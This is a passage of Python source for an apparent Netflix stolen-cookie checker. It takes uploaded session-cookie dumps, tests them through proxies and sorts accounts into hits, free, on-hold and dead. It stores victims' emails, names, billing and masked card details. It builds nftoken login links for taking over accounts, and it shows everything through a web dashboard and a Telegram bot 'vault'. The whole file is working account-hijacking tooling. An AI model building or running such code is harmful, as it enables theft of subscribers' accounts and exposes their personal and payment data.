        RUNTIME_STATS["accounts_checking"] += total

    def calc_cpm():
        elapsed = max(0.001, time.time() - start)
        return int((done[0] / elapsed) * 60) if done[0] > 0 else 0

    def worker():
        while True:
            try:
                task = q.get_nowait()
            except queue.Empty:
                break
            time.sleep(random.uniform(0.08, 0.35))
            bundle = task["bundle"]
            netscape = bundle.get("netscape", "")
            cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape)
            fp = cookie_fp(cookies)

            if not has_required_cookies(cookies):
                append_bucket_entry(BROKEN_DIR, "broken", netscape)
                with lock:
                    counts["broken"] += 1
                    done[0] += 1
                    cpm = calc_cpm()
                    snap = dict(counts)
                    d_now = done[0]
                _bump_stat("broken", bucket="broken")
                _bump_stat("accounts_checked_total")
                if progress_cb:
                    progress_cb(d_now, total, cpm, snap, task["file"])
                continue

            with lock:
                already_known = bool(fp and fp in existing_fps)
            if already_known:
                with lock:
                    counts["skipped"] += 1
                    done[0] += 1
                    cpm = calc_cpm()
                    snap = dict(counts)
                    d_now = done[0]
                _bump_stat("accounts_checked_total")
                if progress_cb:
                    progress_cb(d_now, total, cpm, snap, task["file"])
                continue

            status, info, nft = check_single_cookie(cookies, proxies)
            email_key = (decode_val((info or {}).get("email")) or "").strip().lower()

            if status == "hit":
                with lock:
                    dup_hit = (fp and fp in existing_fps) or (email_key and email_key in existing_emails)
                    if not dup_hit:
                        if fp:
                            existing_fps.add(fp)
                        if email_key:
                            existing_emails.add(email_key)
                if dup_hit:
                    with lock:
                        counts["skipped"] += 1
                        done[0] += 1
                        cpm = calc_cpm()
                        snap = dict(counts)
                        d_now = done[0]
                else:
                    store = read_hits_store_fresh()
                    hit_id = fp or uuid.uuid4().hex[:10]
                    store[hit_id] = {
                        "id": hit_id,
                        "cookie_fp": fp,
                        "cookie": netscape,
                        "info": enrich_plan_metadata(info, subscribed=True),
                        "nftoken": nft,
                        "checked_at": datetime.now(timezone.utc).isoformat(),
                    }
                    write_hits_store_fresh(store)
                    with lock:
                        counts["hits"] += 1
                        done[0] += 1
                        cpm = calc_cpm()
                        snap = dict(counts)
                        d_now = done[0]
                    _bump_stat("hits_added")
            elif status == "free":
                append_bucket_entry(FREE_DIR, "free", f"{info.get('email') or fp}\n{netscape}")
                with lock:
                    counts["free"] += 1
                    done[0] += 1
                    cpm = calc_cpm()
                    snap = dict(counts)
                    d_now = done[0]
                _bump_stat("free", bucket="free")
            elif status == "on_hold":
                append_bucket_entry(HOLD_DIR, "on_hold", f"{info.get('email') or fp}\n{netscape}")
                with lock:
                    counts["on_hold"] += 1
                    done[0] += 1
                    cpm = calc_cpm()
                    snap = dict(counts)
                    d_now = done[0]
                _bump_stat("on_hold", bucket="on_hold")
            else:
                append_bucket_entry(DEAD_DIR, "dead", f"{info.get('email') or fp}\n{netscape}")
                with lock:
                    counts["dead"] += 1
                    done[0] += 1
                    cpm = calc_cpm()
                    snap = dict(counts)
                    d_now = done[0]
                _bump_stat("dead", bucket="dead")

            _bump_stat("accounts_checked_total")
            _set_stat("last_cpm", cpm)
            if progress_cb:
                progress_cb(d_now, total, cpm, snap, task["file"])

    workers = [threading.Thread(target=worker, daemon=True) for _ in range(threads_n)]
    for w in workers:
        w.start()
    for w in workers:
        w.join()

    with STATS_LOCK:
        RUNTIME_STATS["accounts_checking"] = max(0, RUNTIME_STATS["accounts_checking"] - total)
    final_cpm = calc_cpm()
    _set_stat("last_cpm", final_cpm)
    return {"total": total, **counts, "cpm": final_cpm}

# ----------------------------------------------------------------------
# Background Mount Watcher + Hit Re-Checker
# ----------------------------------------------------------------------
def _list_inbox_files():
    ensure_layout()
    found = []
    for entry in sorted(os.listdir(INBOX_DIR)):
        p = os.path.join(INBOX_DIR, entry)
        if os.path.isfile(p) and not entry.startswith("."):
            found.append(p)
    return found

def _cleanup_path(path):
    if not _env_bool("DELETE_PROCESSED_SOURCE", True):
        return
    try:
        if os.path.isdir(path):
            shutil.rmtree(path, ignore_errors=True)
        elif os.path.exists(path):
            os.remove(path)
    except Exception:
        pass

def mount_watcher_loop(bot_token):
    interval = _env_int("SCAN_INTERVAL_SEC", 15, minimum=5)
    while True:
        try:
            files = _list_inbox_files()
            random.shuffle(files)
            for src_file in files:
                fname = os.path.basename(src_file)
                _set_stat("mode", "checking_inbox")
                _set_stat("current_file", fname)
                work_sub = os.path.join(WORK_DIR, f"job_{uuid.uuid4().hex[:8]}")
                os.makedirs(work_sub, exist_ok=True)
                try:
                    extracted_target = extract_archive_if_needed(src_file, work_sub)
                    res = run_random_single_check(extracted_target)
                    _bump_stat("files_processed")
                    _cleanup_path(src_file)
                    _cleanup_path(work_sub)
                    _bump_stat("files_removed")
                    gid = get_group_chat_id()
                    if bot_token and gid and res["total"] > 0:
                        tg_send(
                            bot_token, gid,
                            f"🧹 <b>Mount Check Done &amp; Cleaned</b>\n"
                            f"• File: <code>{html.escape(fname)}</code>\n"
                            f"• Hits: <code>{res['hits']}</code> | Skip: <code>{res['skipped']}</code> | "
                            f"Free: <code>{res['free']}</code> | Hold: <code>{res['on_hold']}</code> | "
                            f"Dead: <code>{res['dead']}</code> | CPM: <code>{res['cpm']}</code>",
                        )
                except Exception as exc:
                    append_bucket_entry(BROKEN_DIR, "archive_err", f"{fname}: {exc}")
                    _cleanup_path(src_file)
                    _cleanup_path(work_sub)
            _set_stat("mode", "idle")
            _set_stat("current_file", "-")
            _set_stat("last_scan", datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"))
        except Exception:
            pass
        time.sleep(interval)

def background_hits_rechecker_loop():
    if not _env_bool("HIT_RECHECK_ENABLED", True):
        return
    interval = _env_int("HIT_RECHECK_INTERVAL_SEC", 1800, minimum=120)
    while True:
        time.sleep(interval)
        try:
            store = read_hits_store_fresh()
            if not store:
                continue
            proxies = load_proxies()
            ids = list(store.keys())
            random.shuffle(ids)
            updated = False
            for hid in ids:
                rec = store.get(hid) or {}
                cookies = cookies_dict_from_netscape(rec.get("cookie", ""))
                if not has_required_cookies(cookies):
                    store.pop(hid, None)
                    _bump_stat("hits_removed")
                    updated = True
                    continue
                status, info, nft = check_single_cookie(cookies, proxies)
                _bump_stat("hits_rechecked")
                if status == "hit":
                    rec["info"] = enrich_plan_metadata({**(rec.get("info") or {}), **info}, subscribed=True)
                    if nft:
                        rec["nftoken"] = nft
                    rec["rechecked_at"] = datetime.now(timezone.utc).isoformat()
                    store[hid] = rec
                    updated = True
                elif status == "on_hold":
                    append_bucket_entry(HOLD_DIR, "recheck_hold", rec.get("cookie", ""))
                    store.pop(hid, None)
                    _bump_stat("hits_removed")
                    updated = True
                elif status == "free":
                    append_bucket_entry(FREE_DIR, "recheck_free", rec.get("cookie", ""))
                    store.pop(hid, None)
                    _bump_stat("hits_removed")
                    updated = True
                else:
                    append_bucket_entry(DEAD_DIR, "recheck_dead", rec.get("cookie", ""))
                    store.pop(hid, None)
                    _bump_stat("hits_removed")
                    updated = True
                time.sleep(random.uniform(0.2, 0.5))
            if updated:
                write_hits_store_fresh(store)
            _set_stat("last_recheck", datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"))
        except Exception:
            pass

# ----------------------------------------------------------------------
# Dashboard Payload + Render Web Server (Fixes 502 Bad Gateway)
# ----------------------------------------------------------------------
def build_plans_catalog_payload():
    rows = []
    for key, spec in BASE_PLAN_SPECS.items():
        rows.append({
            "plan_key": key,
            "plan": spec["label"],
            "price": spec["price"],
            "devices": spec["devices"],
            "downloads": spec["downloads"],
            "quality": spec["quality"],
            "supported": spec["supported"],
            "by_country": COUNTRY_PLAN_CATALOG,
        })
    return {"plans": rows, "country_catalog": COUNTRY_PLAN_CATALOG}

def build_dashboard_payload():
    store = read_hits_store_fresh()
    stats = _snapshot_stats()
    by_country = Counter()
    by_plan = Counter()
    matrix = Counter()

    for rec in store.values():
        if not isinstance(rec, dict):
            continue
        info = enrich_plan_metadata(rec.get("info") or {}, subscribed=True)
        country = (decode_val(info.get("countryOfSignup")) or "??").upper()
        plan_key, plan_label = derive_plan(info, True)
        spec = resolve_country_plan_spec(country, plan_key)
        by_country[country] += 1
        by_plan[plan_label] += 1
        matrix[(country, plan_label, spec["price"], spec["devices"], spec["downloads"])] += 1

    return {
        "status": "online",
        "fqdn": FQDN,
        "url": f"https://{FQDN}",
        "mount_path": MOUNT_PATH,
        "threads": get_threads(),
        "stats": stats,
        "stored_hits": len(store),
        "hits_by_country": [{"country": k, "count": v} for k, v in by_country.most_common()],
        "hits_by_plan": [{"plan": k, "count": v} for k, v in by_plan.most_common()],
        "country_membership_matrix": [
            {
                "country": c,
                "plan": p,
                "price": pr,
                "devices": dev,
                "downloads": dl,
                "count": cnt,
            }
            for (c, p, pr, dev, dl), cnt in matrix.most_common()
        ],
    }

DASHBOARD_HTML = """<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width,initial-scale=1" />
<title>AIO Vault Showcase Dashboard</title>
<style>
  :root { --bg:#090b10; --card:#121722; --line:#222b3d; --txt:#eef3ff; --mut:#8fa0bd; --acc:#e50914; --ok:#19c37d; }
  * { box-sizing:border-box; margin:0; padding:0; font-family:Inter,system-ui,-apple-system,sans-serif; }
  body { background:radial-gradient(circle at top,#1c1020 0%,var(--bg) 52%); color:var(--txt); min-height:100vh; padding:28px; }
  .wrap { max-width:1040px; margin:0 auto; }
  .top { display:flex; justify-content:space-between; align-items:center; gap:16px; margin-bottom:24px; flex-wrap:wrap; }
  .brand h1 { font-size:24px; letter-spacing:-0.02em; }
  .brand p { color:var(--mut); font-size:13px; margin-top:4px; }
  .pill { background:rgba(25,195,125,0.14); border:1px solid rgba(25,195,125,0.4); color:#7ef2be; padding:6px 12px; border-radius:999px; font-size:12px; font-weight:600; }
  .grid { display:grid; grid-template-columns:repeat(auto-fit,minmax(180px,1fr)); gap:14px; margin-bottom:20px; }
  .card { background:var(--card); border:1px solid var(--line); border-radius:16px; padding:18px; }
  .lbl { color:var(--mut); font-size:12px; text-transform:uppercase; letter-spacing:0.06em; }
  .val { font-size:28px; font-weight:700; margin-top:8px; }
  .sub { color:var(--mut); font-size:12px; margin-top:6px; }
  .cols { display:grid; grid-template-columns:repeat(auto-fit,minmax(320px,1fr)); gap:16px; margin-bottom:16px; }
  .row { margin-top:12px; }
  .row-top { display:flex; justify-content:space-between; font-size:13px; margin-bottom:6px; }
  .bar { height:8px; background:#1c2434; border-radius:999px; overflow:hidden; }
  .fill { height:100%; background:linear-gradient(90deg,var(--acc),#ff5c66); border-radius:999px; }
  .fill.plan { background:linear-gradient(90deg,#3b82f6,#19c37d); }
  .empty { color:var(--mut); font-size:13px; margin-top:12px; }
  .matrix-item { display:flex; justify-content:space-between; gap:12px; padding:10px 0; border-bottom:1px solid var(--line); font-size:13px; flex-wrap:wrap; }
  .matrix-item:last-child { border-bottom:none; }
</style>
</head>
<body>
<div class="wrap">
  <div class="top">
    <div class="brand">
      <h1>🎬 AIO Vault Telemetry Showcase</h1>
      <p id="meta">Host: __FQDN__ • Mount: __MOUNT__ • Auto-refreshing every 4s</p>
    </div>
    <div class="pill" id="statusPill">● ONLINE</div>
  </div>
  <div class="grid">
    <div class="card"><div class="lbl">Checking Now</div><div class="val" id="checking">0</div><div class="sub" id="curFile">File: -</div></div>
    <div class="card"><div class="lbl">Accounts Checked</div><div class="val" id="checkedTotal">0</div><div class="sub" id="cpm">CPM: 0</div></div>
    <div class="card"><div class="lbl">Stored Hits</div><div class="val" id="storedHits">0</div><div class="sub" id="threads">Threads: 12</div></div>
    <div class="card"><div class="lbl">Buckets (F/H/D/B)</div><div class="val" id="buckets">0/0/0/0</div><div class="sub" id="mode">Mode: idle</div></div>
  </div>
  <div class="cols">
    <div class="card">
      <div class="lbl">🌍 Hits by Country</div>
      <div id="countries"></div>
    </div>
    <div class="card">
      <div class="lbl">💎 Hits by Plan</div>
      <div id="plans"></div>
    </div>
  </div>
  <div class="card">
    <div class="lbl">📦 Country Membership &amp; Device Tiers</div>
    <div id="matrix"></div>
  </div>
</div>
<script>
function renderBars(elId, items, key, cls) {
  const el = document.getElementById(elId);
  if (!items || !items.length) {
    el.innerHTML = '<div class="empty">No hits recorded yet.</div>';
    return;
  }
  const max = Math.max(...items.map(x => x.count), 1);
  el.innerHTML = items.map(x => {
    const pct = Math.max(4, Math.round((x.count / max) * 100));
    return `<div class="row"><div class="row-top"><span>${x[key]}</span><strong>${x.count}</strong></div><div class="bar"><div class="fill ${cls}" style="width:${pct}%"></div></div></div>`;
  }).join('');
}
function renderMatrix(items) {
  const el = document.getElementById('matrix');
  if (!items || !items.length) {
    el.innerHTML = '<div class="empty">No membership tiers recorded yet.</div>';
    return;
  }
  el.innerHTML = items.map(x =>
    `<div class="matrix-item"><span>🌍 <b>${x.country}</b> · ${x.plan} (${x.price})</span><span>📺 ${x.devices} dev · ⬇️ ${x.downloads} DL · <b>${x.count}</b></span></div>`
  ).join('');
}
async function refresh() {
  try {
    const r = await fetch('/api/stats', { cache: 'no-store' });
    const d = await r.json();
    const s = d.stats || {};
    const b = s.bucket_counts || {};
    document.getElementById('checking').textContent = s.accounts_checking ?? 0;
    document.getElementById('checkedTotal').textContent = s.accounts_checked_total ?? 0;
    document.getElementById('storedHits').textContent = d.stored_hits ?? 0;
    document.getElementById('buckets').textContent = `${b.free||0}/${b.on_hold||0}/${b.dead||0}/${b.broken||0}`;
    document.getElementById('curFile').textContent = `File: ${s.current_file || '-'}`;
    document.getElementById('cpm').textContent = `CPM: ${s.last_cpm ?? 0}`;
    document.getElementById('threads').textContent = `Threads: ${d.threads ?? 12}`;
    document.getElementById('mode').textContent = `Mode: ${s.mode || 'idle'}`;
    document.getElementById('meta').textContent = `Host: ${d.fqdn || '__FQDN__'} • Mount: ${d.mount_path} • Last scan: ${s.last_scan || 'Never'}`;
    renderBars('countries', d.hits_by_country, 'country', '');
    renderBars('plans', d.hits_by_plan, 'plan', 'plan');
    renderMatrix(d.country_membership_matrix);
  } catch (e) {
    document.getElementById('statusPill').textContent = '● RETRYING';
  }
}
refresh();
setInterval(refresh, 4000);
</script>
</body>
</html>
"""

class _DashboardHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        return

    def _send_bytes(self, code, content_type, body):
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store, no-cache, must-revalidate")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        path = (self.path or "/").split("?", 1)[0]
        if path in ("/", "/dashboard"):
            page = DASHBOARD_HTML.replace("__FQDN__", html.escape(FQDN)).replace("__MOUNT__", html.escape(MOUNT_PATH))
            self._send_bytes(200, "text/html; charset=utf-8", page.encode("utf-8"))
        elif path == "/health":
            self._send_bytes(200, "application/json; charset=utf-8", b'{"ok":true}')
        elif path == "/api/plans":
            payload = json.dumps(build_plans_catalog_payload(), ensure_ascii=False).encode("utf-8")
            self._send_bytes(200, "application/json; charset=utf-8", payload)
        elif path == "/api/stats":
            payload = json.dumps(build_dashboard_payload(), ensure_ascii=False).encode("utf-8")
            self._send_bytes(200, "application/json; charset=utf-8", payload)
        else:
            self._send_bytes(404, "application/json; charset=utf-8", b'{"error":"not_found"}')

def start_dashboard_server():
    port = _env_int("PORT", 10000, minimum=1, maximum=65535)
    server = ThreadingHTTPServer(("0.0.0.0", port), _DashboardHandler)
    threading.Thread(target=server.serve_forever, daemon=True, name="render-http").start()
    print(f"Dashboard listening on http://0.0.0.0:{port} (https://{FQDN})")

# ----------------------------------------------------------------------
# Telegram Bot API + cbgram Upload Fallback
# ----------------------------------------------------------------------
def _esc(s):
    return str(s or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def _user_greeting_name(from_obj):
    f = (from_obj or {}).get("first_name") or ""
    l = (from_obj or {}).get("last_name") or ""
    u = (from_obj or {}).get("username") or ""
    full = f"{f} {l}".strip()
    return full or (f"@{u}" if u else "Friend")

def tg_api(token, method, payload=None, timeout=35):
    try:
        r = HTTP_SESSION.post(f"https://api.telegram.org/bot{token}/{method}", json=payload or {}, timeout=timeout)
        return r.json()
    except Exception:
        return {"ok": False}

def tg_answer_cb(token, cq_id, text="", show_alert=False):
    payload = {"callback_query_id": cq_id, "cache_time": 0, "show_alert": bool(show_alert)}
    if text:
        payload["text"] = text[:190]
    tg_api(token, "answerCallbackQuery", payload, timeout=15)

def tg_send(token, chat_id, text, reply_markup=None):
    p = {"chat_id": chat_id, "text": text[:4000], "parse_mode": "HTML", "disable_web_page_preview": True}
    if reply_markup:
        p["reply_markup"] = reply_markup
    return tg_api(token, "sendMessage", p)

def tg_edit(token, chat_id, msg_id, text, reply_markup=None):
    p = {"chat_id": chat_id, "message_id": msg_id, "text": text[:4000], "parse_mode": "HTML", "disable_web_page_preview": True}
    if reply_markup:
        p["reply_markup"] = reply_markup
    res = tg_api(token, "editMessageText", p)
    if not res.get("ok"):
        desc = str(res.get("description") or "").lower()
        if "message is not modified" in desc:
            return {"ok": True}
    return res

def _cbgram_creds():
    api_id_raw = (os.environ.get("TG_API_ID") or os.environ.get("API_ID") or "").strip()
    api_hash = (os.environ.get("TG_API_HASH") or os.environ.get("API_HASH") or "").strip()
    token = (os.environ.get("BOT_TOKEN") or "").strip()
    if not (CBGRAM_AVAILABLE and api_id_raw.isdigit() and api_hash and token):
        return None
    return int(api_id_raw), api_hash, token

async def _upload_via_cbgram(chat_id, file_path, caption=""):
    creds = _cbgram_creds()
    if not creds or not os.path.isfile(file_path):
        return False
    api_id, api_hash, bot_token = creds
    session_path = os.path.join(WORK_DIR, "cbgram_uploader")
    for attempt in range(1, 4):
        client = CbClient(session_path, api_id=api_id, api_hash=api_hash, bot_token=bot_token, workdir=WORK_DIR)
        try:
            async with client:
                await client.send_document(chat_id=chat_id, document=file_path, caption=caption[:1024])
            return True
        except Exception:
            await asyncio.sleep(1.5 * attempt)
    return False

def tg_send_document_safe(token, chat_id, file_path, caption=""):
    if _cbgram_creds():
        try:
            loop = asyncio.new_event_loop()
            ok = loop.run_until_complete(_upload_via_cbgram(chat_id, file_path, caption))
            loop.close()
            if ok:
                return {"ok": True}
        except Exception:
            pass
    try:
        with open(file_path, "rb") as fh:
            r = HTTP_SESSION.post(
                f"https://api.telegram.org/bot{token}/sendDocument",
                data={"chat_id": str(chat_id), "caption": caption[:1024]},
                files={"document": (os.path.basename(file_path), fh)},
                timeout=(15, 120),
            )
        return r.json()
    except Exception as exc:
        return {"ok": False, "error": str(exc)}

# ----------------------------------------------------------------------
# Rich Animated UI Builders (Short Safe callback_data <= 64 bytes)
# ----------------------------------------------------------------------
def _ordered_hit_ids(store=None):
    data = store if store is not None else read_hits_store_fresh()
    return sorted(data.keys())

def _ui_frame():
    return random.choice(PULSE_FRAMES)

def build_welcome_text(from_obj):
    name = _esc(_user_greeting_name(from_obj))
    dash = build_dashboard_payload()
    stats = dash["stats"]
    pulse = _ui_frame()
    top_countries = ", ".join(f"{x['country']}:{x['count']}" for x in dash["hits_by_country"][:4]) or "None"
    top_plans = ", ".join(f"{x['plan']}:{x['count']}" for x in dash["hits_by_plan"][:4]) or "None"
    return (
        f"{pulse} <b>Welcome, {name}!</b> {pulse}\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏳ <b>Checking:</b> <code>{stats['accounts_checking']}</code> | "
        f"💾 <b>Hits:</b> <code>{dash['stored_hits']}</code>\n"
        f"⚡ <b>CPM:</b> <code>{stats['last_cpm']}</code> | <b>Mode:</b> <code>{_esc(stats['mode'])}</code>\n"
        f"🌍 <b>Countries:</b> <code>{_esc(top_countries)}</code>\n"
        f"💎 <b>Plans:</b> <code>{_esc(top_plans)}</code>\n"
        f"🌐 <b>Showcase:</b> <code>https://{_esc(FQDN)}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "✨ Use the rich buttons below for instant pop-ups &amp; 10/page vault."
    )

def build_welcome_kb(user_id):
    fx = _ui_frame()
    rows = [
        [
            {"text": f"{fx} Vault (10/page)", "callback_data": "p:0"},
            {"text": "📊 Live Dashboard", "callback_data": "dash"},
        ],
        [
            {"text": "🔄 Sync & Pop-up", "callback_data": "home"},
            {"text": "🌐 Open Web UI", "url": f"https://{FQDN}"},
        ],
    ]
    if is_admin(user_id):
        rows.append([
            {"text": "📈 Mount Stats", "callback_data": "stats"},
            {"text": "🧹 Clear Hits", "callback_data": "clear"},
        ])
    return {"inline_keyboard": rows}

def build_hits_kb(hit_ids, page=0, page_size=10):
    total = len(hit_ids)
    max_p = max(0, (total - 1) // page_size) if total else 0
    page = max(0, min(page, max_p))
    start = page * page_size
    chunk = hit_ids[start:start + page_size]
    store = read_hits_store_fresh()
    rows = []
    for offset, hid in enumerate(chunk):
        idx = start + offset
        info = enrich_plan_metadata((store.get(hid) or {}).get("info") or {}, subscribed=True)
        country = info.get("countryOfSignup") or "??"
        badge = info.get("planBadge") or "💎"
        plan_lbl = info.get("localizedPlanName") or "Plan"
        devs = info.get("maxStreams") or "?"
        email = info.get("email") or hid
        rows.append([
            {
                "text": f"{idx + 1}. 🌍 {country} {badge} {plan_lbl} ({devs}d) · {email[:14]}",
                "callback_data": f"h:{idx}:{page}",
            }
        ])
    nav = []
    if page > 0:
        nav.append({"text": "⬅️ Prev", "callback_data": f"p:{page - 1}"})
    if start + page_size < total:
        nav.append({"text": "Next ➡️", "callback_data": f"p:{page + 1}"})
    if nav:
        rows.append(nav)
    rows.append([
        {"text": "📊 Dashboard", "callback_data": "dash"},
        {"text": "🏠 Home", "callback_data": "home"},
    ])
    return {"inline_keyboard": rows}

def build_account_card(rec, return_page=0):
    info = enrich_plan_metadata((rec or {}).get("info") or {}, subscribed=True)
    nft = (rec or {}).get("nftoken") or {}
    tok = nft.get("token")
    banner = random.choice(CARD_BANNERS)
    badge = info.get("planBadge") or "💎"
    lines = [
        f"{banner} <b>NETFLIX ACCOUNT SHOWCASE</b> {banner}",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"👤 <b>Owner:</b> {_esc(info.get('accountOwnerName') or 'UNKNOWN')}",
        f"📧 <b>Email:</b> <code>{_esc(info.get('email') or 'UNKNOWN')}</code>",
        f"🌍 <b>Country:</b> {_esc(info.get('countryOfSignup') or '??')}",
        f"{badge} <b>Plan:</b> {_esc(info.get('localizedPlanName') or 'Unknown')} ({_esc(info.get('planPrice') or 'N/A')})",
        f"📺 <b>Devices:</b> <code>{_esc(info.get('deviceLimitDisplay') or '2 devices')}</code> | 🎞️ <b>Quality:</b> <code>{_esc(info.get('videoQuality') or '1080p')}</code>",
        f"📱 <b>Supported:</b> {_esc(info.get('supportedDevicesText') or 'Standard access')}",
        f"🗓️ <b>Next Billing:</b> <code>{_esc(info.get('nextBillingDate') or 'UNKNOWN')}</code>",
        f"💳 <b>Payment:</b> {_esc(info.get('paymentMethodType') or 'N/A')} {_esc(info.get('maskedCard') or '')}",
        f"⏸️ <b>On Hold:</b> {_esc(info.get('holdStatus') or 'No')}",
        f"🎭 <b>Profiles:</b> <code>{_esc(info.get('profilesDisplay') or 'None')}</code>",
    ]
    btns = []
    if tok:
        lines.append(f"🔑 <b>NFToken:</b> <code>{_esc(tok)}</code>")
        lines.append(f"⏳ <b>Expires:</b> <code>{_esc(nft.get('expires_at_utc') or 'N/A')}</code>")
        btns.append([
            {"text": "📱 Mobile", "url": f"https://www.netflix.com/unsupported?nftoken={tok}"},
            {"text": "🖥️ PC", "url": f"https://www.netflix.com/login?nftoken={tok}"},
            {"text": "📺 TV", "url": f"https://www.netflix.com/tv8?nftoken={tok}"},
        ])
    btns.append([
        {"text": "⬅️ Back", "callback_data": f"p:{return_page}"},
        {"text": "🏠 Home", "callback_data": "home"},
    ])
    return "\n".join(lines), {"inline_keyboard": btns}

def _dashboard_text():
    d = build_dashboard_payload()
    s = d["stats"]
    c_lines = "\n".join(f"• <code>{_esc(x['country'])}</code>: <b>{x['count']}</b>" for x in d["hits_by_country"][:10]) or "• None"
    p_lines = "\n".join(f"• <b>{_esc(x['plan'])}</b>: <code>{x['count']}</code>" for x in d["hits_by_plan"][:8]) or "• None"
    return (
        "📊 <b>LIVE HITS DASHBOARD</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏳ Checking: <code>{s['accounts_checking']}</code> | Checked: <code>{s['accounts_checked_total']}</code>\n"
        f"💾 Stored Hits: <code>{d['stored_hits']}</code> | ⚡ CPM: <code>{s['last_cpm']}</code>\n"
        f"🌐 Showcase: <code>https://{_esc(FQDN)}</code>\n\n"
        f"<b>🌍 Hits by Country</b>\n{c_lines}\n\n"
        f"<b>💎 Hits by Plan</b>\n{p_lines}"
    )

def _stats_text():
    s = _snapshot_stats()
    bc = s["bucket_counts"]
    return (
        "📈 <b>Mount Stats</b>\n"
        f"• Processed/Removed: <code>{s['files_processed']}/{s['files_removed']}</code>\n"
        f"• Hits Added/Rechecked/Removed: <code>{s['hits_added']}/{s['hits_rechecked']}/{s['hits_removed']}</code>\n"
        f"• Free/Hold/Dead/Broken: <code>{bc['free']}/{bc['on_hold']}/{bc['dead']}/{bc['broken']}</code>"
    )

def animate_check_to_inbox(token, chat_id, msg_id, local_path, fname):
    tick = [0]
    last_edit = [0.0]

    def on_prog(done, total, cpm, counts, cur_file):
        now = time.time()
        if done < total and (now - last_edit[0]) < 1.8:
            return
        last_edit[0] = now
        frame = SPINNER_FRAMES[tick[0] % len(SPINNER_FRAMES)]
        tick[0] += 1
        pct = int((done / total) * 100) if total else 0
        bar = "▰" * int(12 * pct / 100) + "▱" * (12 - int(12 * pct / 100))
        tg_edit(
            token, chat_id, msg_id,
            f"{frame} <b>Single-by-Single Random Checking</b>\n"
            f"<code>[{bar}] {pct}%</code> ({done}/{total})\n"
            f"⚡ <b>CPM:</b> <code>{cpm}</code> | 📄 <code>{_esc(cur_file)}</code>\n"
            f"✅ Hits: <code>{counts['hits']}</code> | ⏭️ Skip: <code>{counts['skipped']}</code> | "
            f"🆓 Free: <code>{counts['free']}</code> | 💀 Dead: <code>{counts['dead']}</code>",
        )

    work_sub = os.path.join(WORK_DIR, f"tg_{uuid.uuid4().hex[:8]}")
    try:
        target = extract_archive_if_needed(local_path, work_sub)
        res = run_random_single_check(target, progress_cb=on_prog)
        tg_edit(
            token, chat_id, msg_id,
            f"🎉 <b>Check Complete!</b> (<code>{_esc(fname)}</code>)\n"
            f"• Total: <code>{res['total']}</code> | ⚡ CPM: <code>{res['cpm']}</code>\n"
            f"• ✅ Hits: <code>{res['hits']}</code> | ⏭️ Skip: <code>{res['skipped']}</code> | "
            f"🆓 Free: <code>{res['free']}</code> | ⏸️ Hold: <code>{res['on_hold']}</code> | 💀 Dead: <code>{res['dead']}</code>",
            reply_markup={"inline_keyboard": [[{"text": "🎬 Open Vault", "callback_data": "p:0"}]]},
        )
    finally:
        _cleanup_path(local_path)
        _cleanup_path(work_sub)

def _process_callback_query(token, cq):
    cq_id = cq.get("id")
    if not cq_id:
        return
    frm = cq.get("from") or {}
    uid = frm.get("id")
    msg = cq.get("message") or {}
    chat_id = (msg.get("chat") or {}).get("id")
    mid = msg.get("message_id")
    data = (cq.get("data") or "").strip()

    if not chat_id or not mid:
        tg_answer_cb(token, cq_id, "Ready", show_alert=False)
        return

    try:
        if data == "home":
            dash = build_dashboard_payload()
            tg_answer_cb(token, cq_id, f"✨ Synced! Hits: {dash['stored_hits']} | Checking: {dash['stats']['accounts_checking']}", show_alert=True)
            tg_edit(token, chat_id, mid, build_welcome_text(frm), reply_markup=build_welcome_kb(uid))
        elif data == "dash":
            dash = build_dashboard_payload()
            tg_answer_cb(token, cq_id, f"📊 Live Dashboard: {dash['stored_hits']} hits on {FQDN}", show_alert=True)
            tg_edit(token, chat_id, mid, _dashboard_text(), reply_markup=build_welcome_kb(uid))
        elif data.startswith("p:"):
            raw_page = data.split(":", 1)[1]
            page = int(raw_page) if raw_page.isdigit() else 0
            store = read_hits_store_fresh()
            ids = _ordered_hit_ids(store)
            if not ids:
                tg_answer_cb(token, cq_id, "📭 No hits stored in mount yet.", show_alert=True)
                tg_edit(token, chat_id, mid, "📭 No hits stored in mount yet.", reply_markup=build_welcome_kb(uid))
                return
            pages = (len(ids) - 1) // 10 + 1
            page = max(0, min(page, pages - 1))
            tg_answer_cb(token, cq_id, f"🎬 Vault Page {page + 1}/{pages}", show_alert=False)
            tg_edit(
                token, chat_id, mid,
                f"🎬 <b>Stored Hits ({len(ids)}) — Page {page + 1}/{pages}</b>",
                reply_markup=build_hits_kb(ids, page, 10),
            )
        elif data.startswith("h:"):
            parts = data.split(":")
            idx = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else -1
            ret_page = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
            store = read_hits_store_fresh()
            ids = _ordered_hit_ids(store)
            if idx < 0 or idx >= len(ids):
                tg_answer_cb(token, cq_id, "⚠️ Account list changed. Refreshing...", show_alert=True)
                tg_edit(token, chat_id, mid, "⚠️ Account list changed. Tap Vault to refresh.", reply_markup=build_welcome_kb(uid))
                return
            rec = store.get(ids[idx])
            if not rec:
                tg_answer_cb(token, cq_id, "⚠️ Account no longer in mount store.", show_alert=True)
                tg_edit(token, chat_id, mid, "⚠️ Account no longer in mount store.", reply_markup=build_welcome_kb(uid))
                return
            info = enrich_plan_metadata((rec or {}).get("info") or {}, subscribed=True)
            tg_answer_cb(token, cq_id, f"💎 {info.get('membershipTierSummary')} · {info.get('deviceLimitDisplay')}", show_alert=True)
            txt, kb = build_account_card(rec, return_page=ret_page)
            tg_edit(token, chat_id, mid, txt, reply_markup=kb)
        elif data == "stats":
            if not is_admin(uid):
                tg_answer_cb(token, cq_id, "⛔ Admin only", show_alert=True)
                return
